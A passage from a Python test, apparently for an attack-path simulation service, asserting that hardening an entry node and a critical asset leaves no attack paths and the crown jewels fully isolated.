                "harden_node_ids": [entry_node["id"], public_cj["id"]],
            },
        )
    ).json()
    assert fully_iso_sim["projected"]["paths_found"] == 0
    assert fully_iso_sim["crown_jewels_fully_isolated"] is True



